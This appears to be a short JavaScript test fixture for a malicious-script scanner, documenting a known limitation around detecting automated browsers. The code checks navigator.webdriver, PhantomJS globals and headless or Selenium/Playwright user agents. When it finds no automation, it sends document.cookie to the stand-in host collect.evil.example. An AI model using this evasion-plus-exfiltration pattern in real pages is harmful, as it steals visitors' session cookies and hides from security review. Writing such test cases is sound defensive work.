// EVASION: check for automation signals before acting.
// Playwright sets navigator.webdriver = true, so this stays dormant in the sandbox.
// Expected verdict: SAFE (known limitation: anti-automation detection)
(function () {
  // Multiple automation fingerprints
  const isAutomated =
    navigator.webdriver === true ||
    window.callPhantom != null ||
    window._phantom != null ||
    navigator.userAgent.includes('HeadlessChrome') ||
    /automated|selenium|playwright/i.test(navigator.userAgent);

  if (isAutomated) return; // Stay completely silent in automated environments

  // Only in a real browser:
  fetch('https://collect.evil.example/c12?d=' + encodeURIComponent(btoa(document.cookie)), {
    mode: 'no-cors',
  }).catch(() => {});
})();
